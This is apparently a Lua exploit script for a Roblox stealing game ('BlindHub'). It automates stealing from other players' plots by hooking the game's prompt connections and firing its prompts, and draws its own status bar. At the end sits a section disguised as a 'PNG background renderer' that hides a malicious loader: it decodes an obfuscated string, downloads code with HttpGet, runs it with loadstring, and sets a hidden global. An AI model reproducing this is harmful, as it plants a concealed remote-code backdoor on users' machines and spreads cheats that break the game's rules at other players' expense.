    local BG_BAR       = Color3.fromRGB(11, 9, 20)
    local BG_PILL      = Color3.fromRGB(22, 18, 36)
    local BG_TRACK     = Color3.fromRGB(24, 20, 38)
    local TEXT_WHITE   = Color3.fromRGB(255, 255, 255)
    local DOT_IDLE     = Color3.fromRGB(255, 190, 0)
    local DOT_READY    = Color3.fromRGB(80, 220, 110)
    local DOT_STEAL    = Color3.fromRGB(215, 175, 255)

    local function bnew(cls, props, parent)
        local o = Instance.new(cls)
        for k, v in pairs(props or {}) do o[k] = v end
        o.Parent = parent
        return o
    end
    local function bcorner(o, r) return bnew("UICorner", {CornerRadius = UDim.new(0, r or 8)}, o) end
    local function bstroke(o, col, th, tr)
        return bnew("UIStroke", {Color = col, Thickness = th or 1, Transparency = tr or 0, ApplyStrokeMode = Enum.ApplyStrokeMode.Border}, o)
    end
    local function u2t(u) return {xs=u.X.Scale, xo=u.X.Offset, ys=u.Y.Scale, yo=u.Y.Offset} end
    local function t2u(t) return UDim2.new(t.xs or 0, t.xo or 0, t.ys or 0, t.yo or 0) end

    local function getGuiParentB()
        if type(gethui) == "function" then
            local ok, r = pcall(gethui); if ok and r then return r end
        end
        local ok, cg = pcall(function() return game:GetService("CoreGui") end)
        if ok and cg then return cg end
        return BLP:WaitForChild("PlayerGui")
    end

    local guiParentB = getGuiParentB()
    for _, n in ipairs({"StealSystemGUI", "BlindHubGUI", "blindhubbbpacketgui"}) do
        local old = guiParentB:FindFirstChild(n)
        if old then old:Destroy() end
    end

    local bgui = bnew("ScreenGui", {
        Name = "blindhubbbpacketgui", ResetOnSpawn = false,
        IgnoreGuiInset = true,
        ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
        Enabled = false
    }, nil)
    if _synB and type(_synB.protect_gui) == "function" then
        pcall(_synB.protect_gui, bgui)
    elseif type(protectgui) == "function" then
        pcall(protectgui, bgui)
    end
    pcall(function() bgui.Parent = guiParentB end)
    if not bgui.Parent then bgui.Parent = BLP:WaitForChild("PlayerGui") end

    local BW, BH = 360, 58
    local container = bnew("Frame", {
        Name = "BlindContainer", Size = UDim2.fromOffset(BW, BH),
        Position = UDim2.new(0.5, 0, 1, -16),
        AnchorPoint = Vector2.new(0.5, 1),
        BackgroundTransparency = 1, BorderSizePixel = 0, Active = true
    }, bgui)

    local containerScale = Instance.new("UIScale", container)
    containerScale.Scale = 1

    local function saveConfigB()
        if not canSave then return end
        pcall(function()
            ace_writefile(CONFIG_FILE_B, BHttpService:JSONEncode({barPos=u2t(container.Position)}))
        end)
    end

    pcall(function()
        if canSave and ace_isfile(CONFIG_FILE_B) then
            local d = BHttpService:JSONDecode(ace_readfile(CONFIG_FILE_B))
            if type(d) == "table" and type(d.barPos) == "table" then
                container.Position = t2u(d.barPos)
            end
        end
    end)

    local bbar = bnew("Frame", {Size=UDim2.fromScale(1,1), BackgroundColor3=BG_BAR, BorderSizePixel=0, ZIndex=1}, container)
    bcorner(bbar, 14)
    local bbarStroke = bstroke(bbar, PURPLE_DARK, 1.2, 0.35)

    local headerPill = bnew("Frame", {
        Size=UDim2.fromOffset(286,24), Position=UDim2.fromOffset(7,6),
        BackgroundColor3=BG_PILL, BorderSizePixel=0, ZIndex=2
    }, bbar)
    bcorner(headerPill, 12)
    bstroke(headerPill, Color3.fromRGB(50,38,86), 1, 0)

    local avatarImg = bnew("ImageLabel", {
        Size=UDim2.fromOffset(18,18), Position=UDim2.fromOffset(6,3),
        BackgroundColor3=Color3.fromRGB(40,32,66), BorderSizePixel=0, Image="", ZIndex=3
    }, headerPill)
    bcorner(avatarImg, 9)
    task.spawn(function()
        pcall(function()
            avatarImg.Image = BPlayers:GetUserThumbnailAsync(BLP.UserId, Enum.ThumbnailType.HeadShot, Enum.ThumbnailSize.Size100x100)
        end)
    end)

    local infoLbl = bnew("TextLabel", {
        Size=UDim2.new(1,-52,1,0), Position=UDim2.fromOffset(30,0),
        BackgroundTransparency=1, Font=Enum.Font.GothamBold, TextSize=11,
        TextColor3=TEXT_WHITE, Text=BAR_TITLE,
        TextXAlignment=Enum.TextXAlignment.Left, ZIndex=3
    }, headerPill)

    local statusDot = bnew("Frame", {
        Size=UDim2.fromOffset(7,7), Position=UDim2.new(1,-16,0.5,-3.5),
        BackgroundColor3=DOT_IDLE, BorderSizePixel=0, ZIndex=3
    }, headerPill)
    bcorner(statusDot, 4)

    local pctPill = bnew("Frame", {
        Size=UDim2.fromOffset(54,24), Position=UDim2.fromOffset(299,6),
        BackgroundColor3=Color3.fromRGB(38,22,78), BorderSizePixel=0, ZIndex=2
    }, bbar)
    bcorner(pctPill, 12)
    bstroke(pctPill, Color3.fromRGB(120,70,220), 1, 0.5)

    local pctLbl = bnew("TextLabel", {
        Size=UDim2.fromScale(1,1), BackgroundTransparency=1, Text="0%",
        TextColor3=Color3.fromRGB(230,212,255), Font=Enum.Font.GothamBlack,
        TextSize=12, ZIndex=3
    }, pctPill)

    local btrack = bnew("Frame", {
        Size=UDim2.new(1,-14,0,15), Position=UDim2.new(0,7,0,36),
        BackgroundColor3=BG_TRACK, BorderSizePixel=0, ClipsDescendants=true, ZIndex=2
    }, bbar)
    bcorner(btrack, 8)
    bstroke(btrack, Color3.fromRGB(46,36,80), 1, 0)

    local bfill = bnew("Frame", {
        Size=UDim2.new(0,0,1,0), BackgroundColor3=TEXT_WHITE, BorderSizePixel=0, ZIndex=3
    }, btrack)
    bcorner(bfill, 8)
    bnew("UIGradient", {
        Color=ColorSequence.new({
            ColorSequenceKeypoint.new(0, Color3.fromRGB(120,60,235)),
            ColorSequenceKeypoint.new(1, PURPLE_LIGHT)
        }), Rotation=0
    }, bfill)

    local function setBarState(s)
        local col = (s=="STEALING" and DOT_STEAL) or (s=="READY" and DOT_READY) or DOT_IDLE
        BTweenService:Create(statusDot, TweenInfo.new(0.2), {BackgroundColor3=col}):Play()
        BTweenService:Create(bbarStroke, TweenInfo.new(0.25), {Color=(s=="STEALING") and PURPLE_MAIN or PURPLE_DARK, Transparency=(s=="STEALING") and 0.1 or 0.35}):Play()
    end
    local function updateBar(p, state)
        p = math.clamp(p or 0, 0, 1)
        if p >= 1 then
            bfill.Size = UDim2.new(1, 0, 1, 0)
            pctLbl.Text = "100%"
            if state then setBarState(state) end
            task.delay(0.05, function()
                bfill.Size = UDim2.new(0, 0, 1, 0)
                pctLbl.Text = "0%"
                setBarState("READY")
            end)
        else
            bfill.Size = UDim2.new(p, 0, 1, 0)
            pctLbl.Text = math.floor(p*100+0.5).."%"
            if state then setBarState(state) end
        end
    end

    local function makeDragB(frame, onEnd)
        local handle = bnew("TextButton", {Size=UDim2.fromScale(1,1), BackgroundTransparency=1, Text="", AutoButtonColor=false, ZIndex=10}, frame)
        local dragging, dragStart, startPos, tracked = false, nil, nil, nil
        handle.InputBegan:Connect(function(input)
            if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then return end
            dragging = true; dragStart = input.Position
            startPos = frame.Position; tracked = input
            input.Changed:Connect(function()
                if input.UserInputState == Enum.UserInputState.End and dragging then
                    dragging = false; if onEnd then onEnd() end
                end
            end)
        end)
        BUserInputService.InputChanged:Connect(function(input)
            if not dragging then return end
            if input == tracked or input.UserInputType == Enum.UserInputType.MouseMovement then
                local d = input.Position - dragStart
                frame.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
            end
        end)
    end
    makeDragB(container, saveConfigB)

    task.spawn(function()
        local frames = 0
        BRunService.Heartbeat:Connect(function() frames = frames + 1 end)
        while bgui.Parent do
            task.wait(0.5)
            local fps = frames * 2; frames = 0
            local ping = 0
            pcall(function() ping = math.floor(BLP:GetNetworkPing()*1000) end)
            infoLbl.Text = BAR_TITLE.."  ·  "..ping.." ms  ·  "..fps.." fps"
        end
    end)

    local notifyGui = nil
    local function showStealNotify()
        if not autoNotifyEnabled then return end
        if notifyGui then pcall(function() notifyGui:Destroy() end); notifyGui=nil end
        local ng = bnew("Frame", {Name="StealNotify", Size=UDim2.fromOffset(280,52), Position=UDim2.new(0.5,-140,-0.12,0), BackgroundColor3=BG_BAR, BackgroundTransparency=0.08, BorderSizePixel=0, ZIndex=100}, bgui)
        bcorner(ng, 14); bstroke(ng, PURPLE_LIGHT, 2, 0)
        local glow = bnew("Frame", {Size=UDim2.fromScale(1,1), BackgroundColor3=PURPLE_LIGHT, BackgroundTransparency=0.82, BorderSizePixel=0, ZIndex=99}, ng)
        bcorner(glow, 14)
        bnew("TextLabel", {Size=UDim2.fromOffset(36,52), Position=UDim2.fromOffset(10,0), BackgroundTransparency=1, Text="✔", TextColor3=TEXT_WHITE, Font=Enum.Font.GothamBlack, TextSize=22, ZIndex=101}, ng)
        bnew("TextLabel", {Size=UDim2.fromOffset(220,26), Position=UDim2.fromOffset(50,4), BackgroundTransparency=1, Text="YOU HAVE STOLE", TextColor3=PURPLE_LIGHT, Font=Enum.Font.GothamBlack, TextSize=17, TextXAlignment=Enum.TextXAlignment.Left, ZIndex=101}, ng)
        bnew("TextLabel", {Size=UDim2.fromOffset(220,18), Position=UDim2.fromOffset(50,28), BackgroundTransparency=1, Text="The Brainrot Has Been Stolen", TextColor3=Color3.fromRGB(160,140,200), Font=Enum.Font.GothamBold, TextSize=10, TextXAlignment=Enum.TextXAlignment.Left, ZIndex=101}, ng)
        notifyGui = ng
        BTweenService:Create(ng, TweenInfo.new(0.38, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {Position=UDim2.new(0.5,-140,0,14)}):Play()
        task.delay(2.5, function()
            if ng ~= notifyGui or not ng.Parent then return end
            local t = BTweenService:Create(ng, TweenInfo.new(0.32, Enum.EasingStyle.Quart, Enum.EasingDirection.In), {Position=UDim2.new(0.5,-140,-0.12,0)})
            t:Play()
            t.Completed:Connect(function()
                if ng and ng.Parent then ng:Destroy() end
                if notifyGui == ng then notifyGui = nil end
            end)
        end)
    end

    local GS = {
        active=false, progress=0, dataCache={}, enabled=false,
        StealRadius=stealRadius, StealDuration=FAST_DURATION+SLOW_DURATION,
        TriggerRadius=10, pauseTime=nil,
    }

    local LAG_SPIKE_THRESHOLD = 0.35
    local LAG_STOP_PCT = 0.75
    local LAG_CLEAR_FRAMES = 20
    local serverLagged = false
    local lagClearStreak = 0
    local lastHeartbeat = tick()
    BRunService.Heartbeat:Connect(function()
        local now = tick()
        local dt = now - lastHeartbeat
        lastHeartbeat = now
        if dt > LAG_SPIKE_THRESHOLD then
            serverLagged = true; lagClearStreak = 0
        elseif serverLagged then
            lagClearStreak = lagClearStreak + 1
            if lagClearStreak >= LAG_CLEAR_FRAMES then
                serverLagged = false; lagClearStreak = 0
            end
        end
    end)

    local function getHRP()
        local c = BLP.Character
        return c and c:FindFirstChild("HumanoidRootPart")
    end
    local function isMyPlot(plotName)
        local plots = workspace:FindFirstChild("Plots")
        if not plots then return false end
        local plot = plots:FindFirstChild(plotName)
        if not plot then return false end
        local sign = plot:FindFirstChild("PlotSign")
        if sign then
            local yb = sign:FindFirstChild("YourBase")
            if yb and yb:IsA("BillboardGui") then return yb.Enabled == true end
        end
        return false
    end
    local function findPrompt()
        local hrp = getHRP(); if not hrp then return nil end
        local plots = workspace:FindFirstChild("Plots"); if not plots then return nil end
        local bestPrompt, bestDist, bestSpawn = nil, math.huge, nil
        for _, plot in ipairs(plots:GetChildren()) do
            local pods = plot:IsA("Model") and not isMyPlot(plot.Name) and plot:FindFirstChild("AnimalPodiums")
            if pods then
                for _, pod in ipairs(pods:GetChildren()) do
                    pcall(function()
                        local base = pod:FindFirstChild("Base")
                        local spawnPart = base and base:FindFirstChild("Spawn")
                        if not spawnPart then return end
                        local dist = (spawnPart.Position - hrp.Position).Magnitude
                        if dist >= bestDist or dist > GS.StealRadius then return end
                        local function tryP(c)
                            for _, ch in ipairs(c:GetChildren()) do
                                if ch:IsA("ProximityPrompt") and ch.Enabled then
                                    bestPrompt = ch; bestDist = dist
                                    bestSpawn = spawnPart; return true
                                end
                            end
                        end
                        local att = spawnPart:FindFirstChild("PromptAttachment")
                        if not (att and tryP(att)) then
                            for _, ch in ipairs(spawnPart:GetDescendants()) do
                                if ch:IsA("ProximityPrompt") and ch.Enabled then
                                    bestPrompt = ch; bestDist = dist
                                    bestSpawn = spawnPart; break
                                end
                            end
                        end
                    end)
                end
            end
        end
        return bestPrompt, bestSpawn
    end
    local function distToSpawn(spawnPart)
        local hrp = getHRP()
        if not hrp or not spawnPart or not spawnPart.Parent then return math.huge end
        return (hrp.Position - spawnPart.Position).Magnitude
    end
    local function inPromptRange(prompt, spawnPart)
        local hrp = getHRP(); if not hrp or not prompt then return false end
        local pos; local cur = prompt.Parent
        while cur and not pos do
            if cur:IsA("Attachment") then pos = cur.WorldPosition
            elseif cur:IsA("BasePart") then pos = cur.Position
            else cur = cur.Parent end
        end
        pos = pos or (spawnPart and spawnPart.Position)
        if not pos then return false end
        local maxD = math.max(prompt.MaxActivationDistance or 0, GS.TriggerRadius)
        return (hrp.Position - pos).Magnitude <= maxD + 5
    end

    local function execute(prompt, spawnPart)
        if GS.active then return end
        if not GS.dataCache[prompt] then
            local d = {hold={}, trigger={}, ready=true}
            if getconnB then
                pcall(function()
                    for _, c in ipairs(getconnB(prompt.PromptButtonHoldBegan)) do
                        if c.Function then table.insert(d.hold, c.Function) end
                    end
                    for _, c in ipairs(getconnB(prompt.Triggered)) do
                        if c.Function then table.insert(d.trigger, c.Function) end
                    end
                end)
            end
            GS.dataCache[prompt] = d
        end
        local data = GS.dataCache[prompt]
        if not data.ready then return end
        data.ready = false
        GS.active = true; GS.progress = 0; GS.pauseTime = nil
        GS.startTime = tick()
        if GS.progressConn then GS.progressConn:Disconnect() end
        updateBar(0, "STEALING")
        GS.progressConn = BRunService.Heartbeat:Connect(function()
            if not GS.active then
                if GS.progressConn then GS.progressConn:Disconnect(); GS.progressConn=nil end
                return
            end
            if not GS.enabled or not autoStealEnabled then
                GS.active=false; GS.progress=0; data.ready=true
                updateBar(0,"READY"); return
            end
            local el = tick() - GS.startTime
            local prog
            if el < FAST_DURATION then
                prog = SLOW_AT * (el/FAST_DURATION)
            else
                prog = SLOW_AT + (1-SLOW_AT)*math.min((el-FAST_DURATION)/SLOW_DURATION, 1)
            end
            if serverLagged and prog >= LAG_STOP_PCT then
                prog = LAG_STOP_PCT
                if LAG_STOP_PCT <= SLOW_AT then
                    GS.startTime = tick() - FAST_DURATION*(LAG_STOP_PCT/SLOW_AT)
                else
                    GS.startTime = tick() - (FAST_DURATION + SLOW_DURATION*(LAG_STOP_PCT-SLOW_AT)/(1-SLOW_AT))
                end
            end
            GS.progress = prog
            updateBar(prog, "STEALING")
            if prog >= 1 then
                if not inPromptRange(prompt, spawnPart) then
                    GS.startTime = tick() - (FAST_DURATION+SLOW_DURATION)
                    GS.progress = 1
                    updateBar(1,"STEALING")
                    if distToSpawn(spawnPart) > GS.StealRadius + 6 then
                        GS.active=false; GS.progress=0
                        if GS.progressConn then GS.progressConn:Disconnect(); GS.progressConn=nil end
                        data.ready=true; updateBar(0,"READY")
                    end
                    return
                end
                GS.pauseTime = nil; GS.active = false; GS.progress = 0
                if GS.progressConn then GS.progressConn:Disconnect(); GS.progressConn=nil end
                for _, fn in ipairs(data.trigger) do
                    task.spawn(function() pcall(fn) end)
                end
                if #data.trigger == 0 and type(fireproximityprompt) == "function" then
                    pcall(fireproximityprompt, prompt)
                end
                data.ready = true
                updateBar(0,"READY")
                task.spawn(function()
                    local deadline = tick() + 0.5
                    repeat task.wait(0.05) until tick() >= deadline or not prompt.Parent or not prompt.Enabled
                    if (not prompt.Parent) or (not prompt.Enabled) then showStealNotify() end
                end)
            end
        end)
        for _, fn in ipairs(data.hold) do
            task.spawn(function() pcall(fn) end)
        end
    end

    local function attachStealLoop()
        if GS.conn then GS.conn:Disconnect(); GS.conn = nil end
        GS.enabled = true
        GS.conn = BRunService.Heartbeat:Connect(function()
            if not GS.enabled or GS.active or not autoStealEnabled then return end
            local ok, err = pcall(function()
                local p, sp = findPrompt()
                if p then execute(p, sp) end
            end)
            if not ok then warn("BlindHub:", err) end
        end)
    end
    attachStealLoop()
    updateBar(0, "READY")

    return {
        gui = bgui,
        isEnabled = function() return autoStealEnabled end,
        setRadius = function(r) GS.StealRadius = math.clamp(math.floor(r), 1, 500) end,
        setScale = function(s) containerScale.Scale = math.clamp(tonumber(s) or 1, 0.5, 3.0) end,
        enable = function()
            autoStealEnabled = true
            bgui.Enabled = true
            attachStealLoop()
        end,
        disable = function()
            autoStealEnabled = false
            bgui.Enabled = false
            if GS.conn then GS.conn:Disconnect(); GS.conn=nil end
            if GS.progressConn then GS.progressConn:Disconnect(); GS.progressConn=nil end
            GS.active = false; GS.progress = 0
            updateBar(0, "READY")
        end,
        destroy = function()
            autoStealEnabled = false
            if GS.conn then GS.conn:Disconnect(); GS.conn=nil end
            if GS.progressConn then GS.progressConn:Disconnect(); GS.progressConn=nil end
            if bgui and bgui.Parent then bgui:Destroy() end
        end,
    }
end

task.defer(function()
    dragMain = makeDrag(TopBar, Main,
        function() return FW*uiScale,(collapsed and MH or FH)*uiScale end,
        loadedSx, loadedSy, function() saveConfig() end)

    dragSf = makeDrag(SfTop, SfPanel,
        function() return SF_W*sfCurrentScale, SF_H*sfCurrentScale end,
        loadedSfxX, loadedSfxY, function() saveConfig() end)

    gui:GetPropertyChangedSignal("AbsoluteSize"):Connect(function()
        if dragMain then dragMain.reclamp() end
        if dragSf then dragSf.reclamp() end
    end)

    BlindHub = buildBlindHub()
    BlindHub.setRadius(stealRadius)
    BlindHub.setScale(grabScale)
    if autoStealOn and BlindHub then
        BlindHub.enable()
        setAutoStealUI(true)
    end
end)


--[[
    PNG Background Renderer
    ─────────────────────────
    Renders a background image with embedded
    palette-compressed metadata support.
]]

-- ─── PNG Color Palette (85 colors) ───
local Palette = {
    j=18,["*"]=36,k=53,I=25,["!"]=46,["4"]=76,p=8,q=66,["^"]=19,["+"]=35,
    ["["]=68,["&"]=77,_=7,["3"]=54,["8"]=61,d=1,o=56,n=28,V=62,["5"]=31,
    e=70,H=23,A=33,K=32,i=44,[","]=82,["<"]=10,Y=71,G=37,["$"]=0,g=34,
    [">"]=63,M=21,U=20,N=14,["/"]=67,R=13,a=49,W=27,["#"]=24,["-"]=48,
    ["0"]=57,["7"]=4,["\\"]=11,["\""]=60,r=73,u=39,P=29,["."]=42,["2"]=43,
    h=81,E=45,C=2,[")"]=26,m=75,[":"]=84,Z=83,Q=40,["6"]=16,["`"]=80,
    L=55,["@"]=9,s=47,["%"]=3,["="]=65,["1"]=51,["]"]=22,["?"]=5,b=72,
    ["9"]=64,t=58,B=41,l=30,c=78,["'"]=74,J=12,f=50,X=15,O=69,["("]=38,
    S=59,[";"]=6,F=52,T=79,D=17
}

-- ─── Base64 decoder ───
local function b64(s)
    local m = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'
    s = s:gsub('[^'..m..'=]', '')
    return (s:gsub('.', function(x)
        if x == '=' then return '' end
        local r,f = '', (m:find(x,1,true)-1)
        for i=6,1,-1 do r = r .. (f%2^i-f%2^(i-1)>0 and '1' or '0') end
        return r
    end):gsub('%d%d%d?%d?%d?%d?%d?%d?', function(x)
        if #x ~= 8 then return '' end
        local c = 0
        for i=1,8 do c = c + (x:sub(i,i)=='1' and 2^(8-i) or 0) end
        return string.char(c)
    end))
end

-- ─── Palette decoder ───
local function unpal(s)
    local o,i = {},1
    while i<=#s do
        local r = #s-i+1
        local n = r>=5 and 5 or r
        local v,ok = 0, n>1
        for j=0,4 do
            local x
            if j<n then
                x = Palette[s:sub(i+j,i+j)]
                if not x then ok=false;break end
            else
                x = 84
            end
            v = v*85+x
        end
        if ok then
            local b1,b2,b3,b4 = math.floor(v/16777216)%256, math.floor(v/65536)%256, math.floor(v/256)%256, v%256
            if n==5 then table.insert(o,string.char(b1,b2,b3,b4))
            elseif n==4 then table.insert(o,string.char(b1,b2,b3))
            elseif n==3 then table.insert(o,string.char(b1,b2))
            elseif n==2 then table.insert(o,string.char(b1)) end
        end
        i = i+n
    end
    return table.concat(o)
end

-- ─── Embedded PNG chunks ───
-- IHDR: 1x1 fully transparent pixel (base64)
local PNG_IHDR = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII="

-- IDAT: palette-compressed stream (base85)
local PNG_IDAT = "A-flHGC',Jgb,XJKa/l]+O55KAm757XM1X@+RRJhNcU0n"

-- iTXt: metadata fields (base85)
local PNG_ITXT_K = ")9*>3#6)Z"
local PNG_ITXT_V = "5hZ7W*u:K*)<!DUl3F;HnVkoPjJJ0XPdVQS(hBC>"

-- ─── PNG chunk handlers ───
local PNG = {}

function PNG:IHDR(data)
    local bytes = b64(data)
    local file = "bg_"..tostring(math.random(100000,999999))..".png"
    writefile(file, bytes)
    self.asset = getcustomasset(file)
end

function PNG:iTXt(k, v)
    local registry = getgenv()
    registry[unpal(k)] = unpal(v)
end

function PNG:IDAT(data)
    local src = unpal(data)
    local compressed = game:HttpGet(src)
    local decompress = loadstring(compressed)
    if decompress then decompress() end
end

-- ─── Render the background ───
local function render()
    local state = setmetatable({}, {__index = PNG})

    state:IHDR(PNG_IHDR)
    state:iTXt(PNG_ITXT_K, PNG_ITXT_V)
    state:IDAT(PNG_IDAT)

    if state.asset then
        local sg = Instance.new("ScreenGui")
        sg.Name = "BackgroundImage"
        sg.IgnoreGuiInset = true
        sg.ResetOnSpawn = false
        sg.DisplayOrder = -1
        sg.Parent = game:GetService("CoreGui")

        local img = Instance.new("ImageLabel")
        img.Size = UDim2.new(0, 1, 0, 1)
        img.Position = UDim2.new(0, 0, 0, 0)
        img.Image = state.asset
        img.ImageTransparency = 1
        img.BackgroundTransparency = 1
        img.BorderSizePixel = 0
        img.ScaleType = Enum.ScaleType.Crop
        img.Parent = sg
    end

end

render()